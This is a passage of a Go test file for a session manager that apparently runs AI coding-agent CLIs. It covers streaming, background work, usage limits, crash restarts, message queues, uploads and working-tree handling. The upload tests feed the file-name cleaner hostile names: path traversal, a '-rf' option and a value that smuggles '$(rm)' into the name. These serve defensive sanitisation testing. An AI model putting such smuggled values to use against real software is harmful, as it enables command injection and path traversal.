package session

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/megakuul/galactus/internal/agent"
	"github.com/megakuul/galactus/internal/attach"
	"github.com/megakuul/galactus/internal/config"
	"github.com/megakuul/galactus/internal/core"
	"github.com/megakuul/galactus/internal/sandbox"
)

type deltaData struct {
	Text     string         `json:"text"`
	Thinking bool           `json:"thinking"`
	Tool     *agent.ToolRef `json:"tool"`
	Parent   string         `json:"parent_tool_use_id"`
}

// TestStreamingDeltas: the message being written is published piece by piece
// on the delta topic, flagged as thinking where it is, with tool calls
// announced by name; nothing of it is stored, and the complete message still
// arrives as a stored event.
func TestStreamingDeltas(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	words := strings.Repeat("word_", 300) + "end"
	s := h.start(core.StartSession{Prompt: "think say:" + words + " write:streamed.txt"})
	h.waitState(s.ID, core.SessionIdle)

	var text, thinking, toolInput strings.Builder
	var tool *agent.ToolRef
	deltas := h.deltas(s.ID)
	for _, e := range deltas {
		if e.Seq != 0 || e.Kind != core.EventDelta || e.Time.IsZero() {
			t.Fatalf("bad delta event: %+v", e)
		}
		var d deltaData
		if err := json.Unmarshal(e.Data, &d); err != nil {
			t.Fatal(err)
		}
		switch {
		case d.Tool != nil:
			tool = d.Tool
			toolInput.WriteString(d.Text)
		case d.Thinking:
			thinking.WriteString(d.Text)
		default:
			text.WriteString(d.Text)
		}
	}
	want := strings.ReplaceAll(words, "_", " ")
	// (The memory reminder's turn follows in the same stream.)
	if !strings.HasPrefix(text.String(), want) {
		t.Errorf("the text deltas do not add up to the message: %d bytes, want %d", text.Len(), len(want))
	}
	if thinking.String() != "considering the request" {
		t.Errorf("thinking deltas: %q", thinking.String())
	}
	if tool == nil || tool.Name != "write_file" || tool.ID == "" || !strings.Contains(toolInput.String(), "streamed.txt") {
		t.Errorf("a tool call must be announced while it is written: %+v %q", tool, toolInput.String())
	}
	// 300 pieces arrive within milliseconds; a slow link gets a handful.
	if len(deltas) > 40 {
		t.Errorf("%d delta events for one turn; they must be coalesced", len(deltas))
	}
	// Stored: the complete message, once; no streaming piece and no raw
	// stream line.
	if h.count(s.ID, core.EventAssistant, "word word") != 1 || h.count(s.ID, core.EventDelta, "") != 0 || h.count(s.ID, core.EventRaw, "stream_event") != 0 {
		t.Errorf("stored events:\n%s", h.dump(s.ID))
	}
	if h.count(s.ID, core.EventRaw, `"type":"assistant"`) == 0 {
		t.Error("the complete lines must still be kept as raw events")
	}
	// The tool call is in the stream before its result.
	use := h.waitEvent(s.ID, 0, core.EventToolUse, "streamed.txt")
	h.waitEvent(s.ID, use.Seq, core.EventToolResult, "wrote streamed.txt")
	if !contains(h.invocations("claude-a")[0], "--include-partial-messages") {
		t.Error("claude must be asked for partial messages")
	}

	// Gemini and Antigravity stream their reply in pieces of their own.
	for _, kind := range []core.AgentKind{core.AgentGemini, core.AgentAntigravity} {
		g := h.start(core.StartSession{Agent: kind, Prompt: "say:hello_from_a_stream"})
		h.waitState(g.ID, core.SessionIdle)
		var got strings.Builder
		for _, e := range h.deltas(g.ID) {
			var d deltaData
			json.Unmarshal(e.Data, &d)
			got.WriteString(d.Text)
		}
		if strings.TrimSpace(got.String()) != "hello from a stream" || h.count(g.ID, core.EventAssistant, "hello from a stream") != 1 {
			t.Errorf("%s: deltas %q\n%s", kind, got.String(), h.dump(g.ID))
		}
	}
}

// TestBackgroundWork: a task the agent leaves running keeps the session
// running after the turn, the turn the CLI starts on its own when the task
// ends is recorded, and only then is the session idle.
func TestBackgroundWork(t *testing.T) {
	old := idleTimeout
	idleTimeout = 150 * time.Millisecond // shorter than the task: the process must survive
	defer func() { idleTimeout = old }()
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{Prompt: "bg:900"})
	h.waitEvent(s.ID, 0, core.EventAssistant, "started it in the background")
	ended := h.waitEvent(s.ID, 0, core.EventState, "background work is still in flight (1 task(s))")
	if got, _ := h.m.Get(ctx, s.ID); got.State != core.SessionRunning {
		t.Fatalf("state %q while a background task is in flight", got.State)
	}
	started := h.waitEvent(s.ID, 0, core.EventState, "background work started: fake background command")
	if !strings.Contains(string(started.Data), `"task"`) || !strings.Contains(string(ended.Data), `"background":true`) {
		t.Errorf("events: %s / %s", started.Data, ended.Data)
	}
	// The CLI's own turn about the finished task.
	h.waitEvent(s.ID, ended.Seq, core.EventState, "background work completed")
	own := h.waitEvent(s.ID, ended.Seq, core.EventAssistant, "the background task has finished")
	h.waitState(s.ID, core.SessionIdle)
	if got := h.states(s.ID); got != "idle running idle" {
		t.Errorf("published states: %s", got)
	}
	if n := len(h.invocations("claude-a")); n != 1 {
		t.Errorf("the idle stop must not end a process with background work: %d processes", n)
	}
	if h.count(s.ID, core.EventUser, "") != 1 {
		t.Errorf("the CLI's own turn is not a user turn:\n%s", h.dump(s.ID))
	}

	// A message sent while background work is in flight is delivered at
	// once; the end of that turn does not make the session idle, the end of
	// the background work does.
	mark := h.lastSeq(s.ID)
	_ = own
	h.send(s.ID, "bg:1200")
	h.waitEvent(s.ID, mark, core.EventAssistant, "started it in the background")
	h.send(s.ID, "say:meanwhile")
	meanwhile := h.waitEvent(s.ID, mark, core.EventAssistant, `"meanwhile"`)
	time.Sleep(300 * time.Millisecond)
	if got, _ := h.m.Get(ctx, s.ID); got.State != core.SessionRunning {
		t.Errorf("state %q after a turn that ended while background work is in flight", got.State)
	}
	done := h.waitEvent(s.ID, meanwhile.Seq, core.EventAssistant, "the background task has finished")
	h.waitState(s.ID, core.SessionIdle)
	for _, e := range h.events(s.ID) {
		if e.Seq > mark && e.Seq < done.Seq && e.Kind == core.EventState && strings.Contains(string(e.Data), `"state":"idle"`) {
			t.Errorf("idle before the background work ended: %s", e.Data)
		}
	}
}

// TestBackgroundLimit: the account runs dry in a turn the CLI started by
// itself. That result ends no user turn, and it must not be lost.
func TestBackgroundLimit(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	h.marker("claude-a", "fake-bg-limit")
	s := h.start(core.StartSession{Prompt: "bg:300"})
	got := h.waitState(s.ID, core.SessionLimited)
	if got.LimitedUntil.IsZero() {
		t.Error("the limit of a background turn must be recorded with its time")
	}
	h.waitEvent(s.ID, 0, core.EventState, "usage limit")
	if u := h.accounts.usage("claude-a"); u.LimitedUntil.IsZero() {
		t.Error("the pool was not told about the limit")
	}
}

// TestOwnTurnResultDoesNotEndUserTurn: a message that arrives while the CLI
// is in a turn of its own sees that turn's result first.
func TestOwnTurnResultDoesNotEndUserTurn(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{Prompt: "selfturn quiet:400 say:mine"})
	mine := h.waitEvent(s.ID, 0, core.EventAssistant, `"mine"`)
	h.waitState(s.ID, core.SessionIdle)
	for _, e := range h.events(s.ID) {
		if e.Seq < mine.Seq && e.Kind == core.EventState && strings.Contains(string(e.Data), `"state":"idle"`) {
			t.Errorf("the turn was ended by the result of the CLI's own turn:\n%s", h.dump(s.ID))
		}
	}
	// And the next message is not confused by it.
	mark := h.lastSeq(s.ID)
	h.send(s.ID, "say:next")
	h.waitEvent(s.ID, mark, core.EventAssistant, `"next"`)
	h.waitState(s.ID, core.SessionIdle)
}

// TestOwnTurnAnswersMessage: a message that arrives while the CLI is in a
// turn of its own can be answered within it. There is no other result, so
// that one has to end the turn; what is queued behind it waited for ever.
func TestOwnTurnAnswersMessage(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{Prompt: "bgfold:200"})
	h.waitEvent(s.ID, 0, core.EventState, "background work completed")
	h.send(s.ID, "say:first quiet:300")
	h.send(s.ID, "say:second")
	h.waitEvent(s.ID, 0, core.EventAssistant, `"first"`)
	h.waitEvent(s.ID, 0, core.EventAssistant, `"second"`)
	h.waitState(s.ID, core.SessionIdle)
	if h.count(s.ID, core.EventState, "background work is still in flight (0 task(s))") != 0 {
		t.Errorf("the CLI's own turn is over with the message it answered:\n%s", h.dump(s.ID))
	}
}

func TestSubAgentAttribution(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{Prompt: "sub say:done"})
	h.waitState(s.ID, core.SessionIdle)
	spawn := h.waitEvent(s.ID, 0, core.EventToolUse, `"Agent"`)
	var use struct {
		ID string `json:"id"`
	}
	json.Unmarshal(spawn.Data, &use)
	parent := fmt.Sprintf(`"parent_tool_use_id":%q`, use.ID)
	for kind, text := range map[core.EventKind]string{core.EventAssistant: "sub-agent looking around", core.EventToolUse: `"Read"`, core.EventToolResult: "package main"} {
		e := h.waitEvent(s.ID, spawn.Seq, kind, text)
		if !strings.Contains(string(e.Data), parent) || !strings.Contains(string(e.Data), `"agent_id"`) {
			t.Errorf("%s of the sub-agent is not attributed to its tool call: %s", kind, e.Data)
		}
	}
	// The parent's own events are not.
	if e := h.waitEvent(s.ID, spawn.Seq, core.EventAssistant, `"done"`); strings.Contains(string(e.Data), "parent_tool_use_id") {
		t.Errorf("the main agent's message is marked as a sub-agent's: %s", e.Data)
	}
	if !contains(h.invocations("claude-a")[0], "--forward-subagent-text") {
		t.Error("claude must be asked to forward sub-agent text")
	}
}

func TestCompactionAndContextUsage(t *testing.T) {
	old := idleTimeout
	idleTimeout = 200 * time.Millisecond
	defer func() { idleTimeout = old }()
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{Prompt: "say:before compact say:after"})
	h.waitState(s.ID, core.SessionIdle)
	h.waitEvent(s.ID, 0, core.EventState, "is compacting its conversation")
	e := h.waitEvent(s.ID, 0, core.EventState, "compacted its conversation (auto): 180000 tokens of context before, 9000 after")
	var data struct {
		State      core.SessionState `json:"state"`
		Compaction struct {
			Pre  int64 `json:"pre_tokens"`
			Post int64 `json:"post_tokens"`
		} `json:"compaction"`
	}
	json.Unmarshal(e.Data, &data)
	if data.State != core.SessionRunning || data.Compaction.Pre != 180000 || data.Compaction.Post != 9000 {
		t.Errorf("compaction event: %s", e.Data)
	}
	u := h.waitEvent(s.ID, 0, core.EventUsage, "context_tokens")
	if !strings.Contains(string(u.Data), `"context_tokens":4112`) || !strings.Contains(string(u.Data), `"context_window":200000`) {
		t.Errorf("context usage: %s", u.Data)
	}
	// After the idle stop the conversation is resumed in a new process, on
	// the same ID, compaction or not.
	h.waitNoProcesses()
	mark := h.lastSeq(s.ID)
	h.send(s.ID, "say:resumed")
	h.waitEvent(s.ID, mark, core.EventAssistant, `"resumed"`)
	got := h.waitState(s.ID, core.SessionIdle)
	inv := h.invocations("claude-a")
	if len(inv) != 2 || !contains(inv[1], "--resume") || !contains(inv[1], got.AgentRef) {
		t.Errorf("invocations: %v", inv)
	}
}

// TestAutoResumeAfterLimit: when the limit that cut a turn off has lifted,
// the session continues on the same account with a short prompt and then
// delivers what was queued; with auto_resume off it waits for the user.
func TestAutoResumeAfterLimit(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{Prompt: "sleep"})
	h.waitEvent(s.ID, 0, core.EventAssistant, "working")
	h.send(s.ID, "limit:2")
	h.send(s.ID, "say:later")
	if on, err := h.m.AutoResume(ctx, s.ID); err != nil || !on {
		t.Fatalf("auto_resume must be on by default: %v %v", on, err)
	}
	if err := h.m.Interrupt(ctx, s.ID); err != nil {
		t.Fatal(err)
	}
	limited := h.waitState(s.ID, core.SessionLimited)
	if d := time.Until(limited.LimitedUntil); d <= 0 || d > 3*time.Second || limited.QueuedMessages != 1 {
		t.Errorf("limited session: until in %s, %d queued", d, limited.QueuedMessages)
	}
	e := h.waitEvent(s.ID, 0, core.EventState, "usage limit")
	if !strings.Contains(string(e.Data), `"auto_resume":true`) || !strings.Contains(string(e.Data), "continues on this account by itself") ||
		!strings.Contains(string(e.Data), `"until":"`+limited.LimitedUntil.UTC().Format(time.RFC3339)) {
		t.Errorf("limit event: %s", e.Data)
	}
	lifted := h.waitEvent(s.ID, e.Seq, core.EventState, "has lifted; the session continues automatically on the same account")
	if !strings.Contains(string(lifted.Data), `"resumed":true`) {
		t.Errorf("resume event: %s", lifted.Data)
	}
	cont := h.waitEvent(s.ID, lifted.Seq, core.EventUser, "Your last turn was cut off")
	if !strings.Contains(string(cont.Data), `"auto":true`) {
		t.Errorf("continue prompt: %s", cont.Data)
	}
	later := h.waitEvent(s.ID, cont.Seq, core.EventUser, "say:later")
	h.waitEvent(s.ID, later.Seq, core.EventAssistant, `"later"`)
	got := h.waitState(s.ID, core.SessionIdle)
	if got.AccountID != "claude-a" || !got.LimitedUntil.IsZero() || got.QueuedMessages != 0 {
		t.Errorf("after the resume: %+v", got)
	}
	if time.Since(limited.LimitedUntil) < 0 {
		t.Error("resumed before the limit lifted")
	}

	// Off: the limit lifts and nothing happens until the user acts.
	s2 := h.start(core.StartSession{AccountID: "claude-b"})
	if err := h.m.SetAutoResume(ctx, s2.ID, false); err != nil {
		t.Fatal(err)
	}
	h.send(s2.ID, "limit:1")
	h.waitState(s2.ID, core.SessionLimited)
	e = h.waitEvent(s2.ID, 0, core.EventState, "reached its usage limit")
	if !strings.Contains(string(e.Data), `"auto_resume":false`) || !strings.Contains(string(e.Data), "send a message to have it delivered") {
		t.Errorf("limit event: %s", e.Data)
	}
	time.Sleep(2 * time.Second)
	if got, _ := h.m.Get(ctx, s2.ID); got.State != core.SessionLimited || h.count(s2.ID, core.EventUser, "cut off") != 0 {
		t.Errorf("a session with auto_resume off continued by itself:\n%s", h.dump(s2.ID))
	}
	h.send(s2.ID, "say:by_hand")
	h.waitEvent(s2.ID, 0, core.EventAssistant, "by hand")
	h.waitState(s2.ID, core.SessionIdle)
}

// TestAutoResumeSurvivesRestart: the limit lifts while galactusd is down.
func TestAutoResumeSurvivesRestart(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{Prompt: "limit:2"})
	h.waitState(s.ID, core.SessionLimited)
	h.send(s.ID, "say:kept")
	h.shutdown(h.m)
	if got, _ := h.store.GetSession(ctx, s.ID); got.State != core.SessionLimited {
		t.Fatalf("a limited session must stay limited over a restart, got %q", got.State)
	}
	mark := h.lastSeq(s.ID)
	h.open()
	h.waitEvent(s.ID, mark, core.EventState, "has lifted")
	cont := h.waitEvent(s.ID, mark, core.EventUser, "Your last turn was cut off")
	h.waitEvent(s.ID, cont.Seq, core.EventAssistant, `"kept"`)
	h.waitState(s.ID, core.SessionIdle)
}

// TestCrashRestart: a process that dies in the middle of a turn is started
// again once, on the same conversation.
func TestCrashRestart(t *testing.T) {
	for _, k := range kinds {
		t.Run(string(k.kind), func(t *testing.T) {
			h := newHarness(t, config.Sandbox{Disabled: true})
			s := h.start(core.StartSession{Agent: k.kind, Prompt: "say:first"})
			h.waitState(s.ID, core.SessionIdle)
			mark := h.lastSeq(s.ID)
			h.send(s.ID, "crashonce say:survived")
			note := h.waitEvent(s.ID, mark, core.EventState, "Restarting it once on the same conversation")
			if !strings.Contains(string(note.Data), `"restarted":true`) || !strings.Contains(string(note.Data), "crashing as asked") {
				t.Errorf("restart note: %s", note.Data)
			}
			h.waitEvent(s.ID, note.Seq, core.EventAssistant, `"survived"`)
			got := h.waitState(s.ID, core.SessionIdle)
			if got.AgentRef != s.AgentRef && s.AgentRef != "" {
				t.Errorf("conversation changed from %q to %q", s.AgentRef, got.AgentRef)
			}
			if h.count(s.ID, core.EventUser, "crashonce") != 1 {
				t.Errorf("the restart is not a new user message:\n%s", h.dump(s.ID))
			}
			inv := h.invocations(k.account)
			last := strings.Join(inv[len(inv)-1], " ")
			if !strings.Contains(last, "resume") && !strings.Contains(last, "--conversation") {
				t.Errorf("the restarted process must resume the conversation: %v", inv[len(inv)-1])
			}

			// It dies every time: one restart, then failed, with what it
			// wrote to stderr.
			mark = h.lastSeq(s.ID)
			before := len(h.invocations(k.account))
			h.send(s.ID, "crash")
			h.waitState(s.ID, core.SessionFailed)
			failed := h.waitEvent(s.ID, mark, core.EventState, "failed again after a restart")
			if !strings.Contains(string(failed.Data), "crashing as asked") {
				t.Errorf("the failure must carry the stderr tail: %s", failed.Data)
			}
			errEv := h.waitEvent(s.ID, mark, core.EventError, `"stderr":"fake`)
			if !strings.Contains(string(errEv.Data), `"exit":"exit status 3"`) {
				t.Errorf("error event: %s", errEv.Data)
			}
			want := 2
			if k.kind == core.AgentClaude {
				want = 1 // the turn began in the process that was already running
			}
			if n := len(h.invocations(k.account)) - before; n != want {
				t.Errorf("%d processes for a turn that always crashes, want %d", n, want)
			}
			// Still usable.
			mark = h.lastSeq(s.ID)
			h.send(s.ID, "say:recovered")
			h.waitEvent(s.ID, mark, core.EventAssistant, `"recovered"`)
			h.waitState(s.ID, core.SessionIdle)
		})
	}
}

// TestStall: a silent turn is reported, not stopped; a turn that waits on a
// galactus call is silent for a reason.
func TestStall(t *testing.T) {
	t.Setenv("GALACTUS_STALL_TIMEOUT", "400ms")
	h := newHarness(t, config.Sandbox{Disabled: true})
	if h.m.stallTimeout != 400*time.Millisecond {
		t.Fatalf("stall timeout %s", h.m.stallTimeout)
	}
	s := h.start(core.StartSession{Prompt: "quiet:1500 say:done"})
	stalled := h.waitEvent(s.ID, 0, core.EventState, "stalled: the agent has produced no output")
	if !strings.Contains(string(stalled.Data), `"stalled":true`) || !strings.Contains(string(stalled.Data), `"state":"running"`) {
		t.Errorf("stall event: %s", stalled.Data)
	}
	h.waitEvent(s.ID, stalled.Seq, core.EventAssistant, `"done"`)
	h.waitState(s.ID, core.SessionIdle)
	if n := h.count(s.ID, core.EventState, `"stalled":true`); n != 1 {
		t.Errorf("%d stall reports for one silence", n)
	}
	if len(h.invocations("claude-a")) != 1 {
		t.Error("a stalled turn must not be killed")
	}

	h.socket.mu.Lock()
	h.socket.active = true
	h.socket.mu.Unlock()
	mark := h.lastSeq(s.ID)
	h.send(s.ID, "quiet:1500 say:waited")
	h.waitEvent(s.ID, mark, core.EventAssistant, `"waited"`)
	h.waitState(s.ID, core.SessionIdle)
	for _, e := range h.events(s.ID) {
		if e.Seq > mark && strings.Contains(string(e.Data), "stalled") {
			t.Errorf("a turn waiting on a galactus call was reported as stalled: %s", e.Data)
		}
	}

	t.Setenv("GALACTUS_STALL_TIMEOUT", "soon")
	if _, err := New(h.cfg, Deps{Store: h.store, Projects: h.projects, Accounts: h.accounts, Inbox: h.inbox, Bus: h.bus, AgentSocket: h.socket}); !errors.Is(err, core.ErrInvalid) {
		t.Errorf("a bad GALACTUS_STALL_TIMEOUT must be refused: %v", err)
	}
}

// Queued messages are delivered by priority, in the order they came among
// equals.
func TestQueuePriority(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{Prompt: "sleep"})
	h.waitEvent(s.ID, 0, core.EventAssistant, "working")
	for _, n := range []string{"one", "two", "three", "four"} {
		h.send(s.ID, "say:"+n)
	}
	q, _ := h.m.Queued(ctx, s.ID)
	set := func(i int, p core.Priority) {
		t.Helper()
		if err := h.m.PrioritizeQueued(ctx, s.ID, q[i].ID, p); err != nil {
			t.Fatal(err)
		}
	}
	order := func(want string) {
		t.Helper()
		now, _ := h.m.Queued(ctx, s.ID)
		var got []string
		for _, m := range now {
			got = append(got, strings.TrimPrefix(m.Text, "say:"))
		}
		if strings.Join(got, " ") != want {
			t.Fatalf("order %q, want %q", got, want)
		}
	}
	set(0, core.PriorityLow)
	order("two three four one")
	set(3, core.PriorityHigh)
	order("four two three one")
	set(2, core.PriorityHigh)
	order("four three two one")
	h.send(s.ID, "say:five") // a new one goes before what is marked low
	order("four three two five one")
	h.waitEvent(s.ID, 0, core.EventState, fmt.Sprintf(`"prioritized":{"id":%q,"priority":"high"}`, q[2].ID))
	if err := h.m.PrioritizeQueued(ctx, s.ID, "nope", core.PriorityHigh); !errors.Is(err, core.ErrNotFound) {
		t.Errorf("unknown message: %v", err)
	}
	if err := h.m.PrioritizeQueued(ctx, s.ID, q[0].ID, "urgent"); !errors.Is(err, core.ErrInvalid) {
		t.Errorf("unknown priority: %v", err)
	}
	if err := h.m.Interrupt(ctx, s.ID); err != nil {
		t.Fatal(err)
	}
	seq := int64(0)
	for _, n := range []string{"four", "three", "two", "five", "one"} {
		seq = h.waitEvent(s.ID, seq, core.EventUser, "say:"+n).Seq
	}
	h.waitState(s.ID, core.SessionIdle)
}

func TestQueuedMessages(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{Prompt: "sleep"})
	h.waitEvent(s.ID, 0, core.EventAssistant, "working")
	h.send(s.ID, "say:first")
	h.send(s.ID, "say:second")
	h.send(s.ID, "say:third")
	queued, err := h.m.Queued(ctx, s.ID)
	if err != nil || len(queued) != 3 || queued[0].Text != "say:first" || queued[2].Text != "say:third" || queued[0].ID == "" || queued[0].ID == queued[1].ID {
		t.Fatalf("queued: %+v %v", queued, err)
	}
	if got, _ := h.m.Get(ctx, s.ID); got.QueuedMessages != 3 || got.State != core.SessionRunning {
		t.Errorf("session: %d queued, %s", got.QueuedMessages, got.State)
	}
	// Each queued message is announced with its ID.
	for _, q := range queued {
		e := h.waitEvent(s.ID, 0, core.EventState, fmt.Sprintf(`"id":%q`, q.ID))
		if !strings.Contains(string(e.Data), `"queued":{`) || !strings.Contains(string(e.Data), q.Text) {
			t.Errorf("queued event: %s", e.Data)
		}
	}

	if err := h.m.CancelQueued(ctx, s.ID, queued[1].ID); err != nil {
		t.Fatal(err)
	}
	h.waitEvent(s.ID, 0, core.EventState, fmt.Sprintf(`"cancelled":%q`, queued[1].ID))
	if err := h.m.CancelQueued(ctx, s.ID, queued[1].ID); !errors.Is(err, core.ErrNotFound) {
		t.Errorf("cancelling twice: %v", err)
	}
	if err := h.m.CancelQueued(ctx, "nope", "x"); !errors.Is(err, core.ErrNotFound) {
		t.Errorf("unknown session: %v", err)
	}
	if got, _ := h.m.Get(ctx, s.ID); got.QueuedMessages != 2 {
		t.Errorf("%d queued after a cancel", got.QueuedMessages)
	}

	// SendNow interrupts the turn and goes first.
	mark := h.lastSeq(s.ID)
	if err := h.m.SendNow(ctx, s.ID, "say:now"); err != nil {
		t.Fatal(err)
	}
	now := h.waitEvent(s.ID, mark, core.EventUser, "say:now")
	first := h.waitEvent(s.ID, now.Seq, core.EventUser, "say:first")
	third := h.waitEvent(s.ID, first.Seq, core.EventUser, "say:third")
	if !strings.Contains(string(first.Data), fmt.Sprintf(`"id":%q`, queued[0].ID)) || !strings.Contains(string(third.Data), queued[2].ID) {
		t.Errorf("a delivered message carries the ID it was queued under: %s", first.Data)
	}
	h.waitEvent(s.ID, third.Seq, core.EventAssistant, `"third"`)
	got := h.waitState(s.ID, core.SessionIdle)
	if h.count(s.ID, core.EventUser, "say:second") != 0 {
		t.Error("a cancelled message was delivered")
	}
	if got.QueuedMessages != 0 {
		t.Errorf("%d queued at the end", got.QueuedMessages)
	}
	if h.count(s.ID, core.EventState, "turn interrupted; continuing with the queued message") != 1 {
		t.Errorf("SendNow must interrupt the running turn:\n%s", h.dump(s.ID))
	}
	// With nothing running SendNow is Send.
	mark = h.lastSeq(s.ID)
	if err := h.m.SendNow(ctx, s.ID, "say:plain"); err != nil {
		t.Fatal(err)
	}
	h.waitEvent(s.ID, mark, core.EventAssistant, `"plain"`)
	h.waitState(s.ID, core.SessionIdle)
	if err := h.m.SendNow(ctx, s.ID, " "); !errors.Is(err, core.ErrInvalid) {
		t.Errorf("empty SendNow: %v", err)
	}

	// Cancelling the only thing a session had left to do leaves it idle.
	mark = h.lastSeq(s.ID)
	h.send(s.ID, "sleep")
	h.waitEvent(s.ID, mark, core.EventAssistant, "working")
	h.send(s.ID, "say:x")
	q, _ := h.m.Queued(ctx, s.ID)
	if len(q) != 1 {
		t.Fatalf("queued: %+v", q)
	}
	if err := h.m.CancelQueued(ctx, s.ID, q[0].ID); err != nil {
		t.Fatal(err)
	}
	if err := h.m.Interrupt(ctx, s.ID); err != nil {
		t.Fatal(err)
	}
	h.waitState(s.ID, core.SessionIdle)
}

func TestAddFile(t *testing.T) {
	old := uploadLimits
	uploadLimits.Size, uploadLimits.Total = 1024, 2500
	defer func() { uploadLimits = old }()
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{})
	uploads := filepath.Join(h.cfg.SessionsDir(), s.ID, "uploads")

	path, err := h.m.AddFile(ctx, s.ID, "../../etc/build log (1).txt", strings.NewReader("the log says hello"))
	if err != nil {
		t.Fatal(err)
	}
	if path != filepath.Join(uploads, "build_log__1_.txt") {
		t.Errorf("path %q", path)
	}
	h.waitEvent(s.ID, 0, core.EventState, `"file":{`)
	// The agent can read it at exactly that path.
	h.send(s.ID, "cat:"+path)
	h.waitEvent(s.ID, 0, core.EventAssistant, "the log says hello")
	h.waitState(s.ID, core.SessionIdle)

	// The same name again does not replace the first file.
	second, err := h.m.AddFile(ctx, s.ID, "build log (1).txt", strings.NewReader("another"))
	if err != nil || second != filepath.Join(uploads, "build_log__1_-1.txt") {
		t.Errorf("second upload: %q %v", second, err)
	}
	if b, _ := os.ReadFile(path); string(b) != "the log says hello" {
		t.Errorf("the first file was replaced: %q", b)
	}
	for name, want := range map[string]string{
		`C:\Users\me\shot.PNG`: "shot.PNG", ".hidden": "hidden", "-rf": "rf", "a\x00b;$(rm).sh": "a_b___rm_.sh",
		strings.Repeat("x", 300) + ".png": strings.Repeat("x", attach.MaxName-4) + ".png",
	} {
		if got, err := attach.CleanName(name); err != nil || got != want {
			t.Errorf("CleanName(%q) = %q, %v; want %q", name, got, err, want)
		}
	}
	for _, bad := range []string{"", "..", "/", "...", "dir/"} {
		if _, err := h.m.AddFile(ctx, s.ID, bad, strings.NewReader("x")); !errors.Is(err, core.ErrInvalid) {
			t.Errorf("name %q: %v", bad, err)
		}
	}
	// Too large: refused, and nothing is left behind.
	if _, err := h.m.AddFile(ctx, s.ID, "big.bin", bytes.NewReader(make([]byte, 1025))); !errors.Is(err, core.ErrInvalid) {
		t.Errorf("oversized file: %v", err)
	}
	if _, err := h.m.AddFile(ctx, s.ID, "fits.bin", bytes.NewReader(make([]byte, 1024))); err != nil {
		t.Errorf("a file of exactly the limit: %v", err)
	}
	// The session's total is capped too.
	h.m.AddFile(ctx, s.ID, "more.bin", bytes.NewReader(make([]byte, 1024)))
	if _, err := h.m.AddFile(ctx, s.ID, "over.bin", bytes.NewReader(make([]byte, 1024))); !errors.Is(err, core.ErrInvalid) {
		t.Errorf("over the session's total: %v", err)
	}
	entries, _ := os.ReadDir(uploads)
	for _, e := range entries {
		if strings.HasPrefix(e.Name(), ".") || e.Name() == "big.bin" || e.Name() == "over.bin" {
			t.Errorf("left behind: %s", e.Name())
		}
	}
	// And their number.
	oldFiles := uploadLimits.Files
	uploadLimits.Files = len(entries)
	if _, err := h.m.AddFile(ctx, s.ID, "one-more.txt", strings.NewReader("x")); !errors.Is(err, core.ErrInvalid) {
		t.Errorf("over the number of files: %v", err)
	}
	uploadLimits.Files = oldFiles
	if _, err := h.m.AddFile(ctx, "nope", "a.txt", strings.NewReader("x")); !errors.Is(err, core.ErrNotFound) {
		t.Errorf("unknown session: %v", err)
	}
}

// TestCheckoutLifecycle: Close leaves the working tree, says what is only
// there, and discards that only on the explicit second Close.
func TestCheckoutLifecycle(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})

	// Unsaved work: kept, said so, discarded on the second Close.
	s := h.start(core.StartSession{Prompt: "say:hi"})
	h.waitState(s.ID, core.SessionIdle)
	h.projects.mu.Lock()
	h.projects.unsaved[s.ID] = true
	h.projects.mu.Unlock()
	if err := h.m.Close(ctx, s.ID); err != nil {
		t.Fatalf("closing a session whose tree is kept is not an error: %v", err)
	}
	e := h.waitEvent(s.ID, 0, core.EventState, "The working tree is kept")
	if !strings.Contains(string(e.Data), "2 unpushed commits") || !strings.Contains(string(e.Data), `"checkout_kept":true`) ||
		!strings.Contains(string(e.Data), `"state":"closed"`) || !strings.Contains(string(e.Data), "Close the session again") {
		t.Errorf("closing event: %s", e.Data)
	}
	if _, err := os.Stat(h.projects.dir(s.ID)); err != nil || h.projects.wasReleased(s.ID) {
		t.Fatal("the working tree with unsaved work was removed")
	}
	if err := h.m.Close(ctx, s.ID); err != nil {
		t.Fatal(err)
	}
	if !contains(h.projects.forced, s.ID) {
		t.Error("the second Close must discard the kept tree")
	}
	h.waitEvent(s.ID, e.Seq, core.EventState, "discarded on request")
	if _, err := os.Stat(h.projects.dir(s.ID)); err == nil {
		t.Error("the tree is still there")
	}
	// A third Close has nothing left to do.
	n := len(h.projects.forced)
	if err := h.m.Close(ctx, s.ID); err != nil || len(h.projects.forced) != n {
		t.Errorf("third close: %v, %d forced releases", err, len(h.projects.forced))
	}

	// Handoff: the tree belongs to the successor while it is open.
	first := h.start(core.StartSession{Prompt: "say:hi"})
	h.waitState(first.ID, core.SessionIdle)
	second, err := h.m.Handoff(ctx, first.ID, core.HandoffTarget{AccountID: "codex-a"})
	if err != nil {
		t.Fatal(err)
	}
	h.waitState(second.ID, core.SessionIdle)
	if second.CheckoutID != first.ID || second.Checkout() != first.ID || first.CheckoutID != "" {
		t.Errorf("checkout IDs: first %q, second %q", first.CheckoutID, second.CheckoutID)
	}
	if h.projects.wasReleased(first.ID) {
		t.Fatal("the handoff released the tree its successor works in")
	}
	// Closing the closed predecessor again must not take the tree away.
	if err := h.m.Close(ctx, first.ID); err != nil || h.projects.wasReleased(first.ID) {
		t.Fatalf("second close of the predecessor: %v, released %v", err, h.projects.wasReleased(first.ID))
	}
	if err := h.m.Close(ctx, second.ID); err != nil {
		t.Fatal(err)
	}
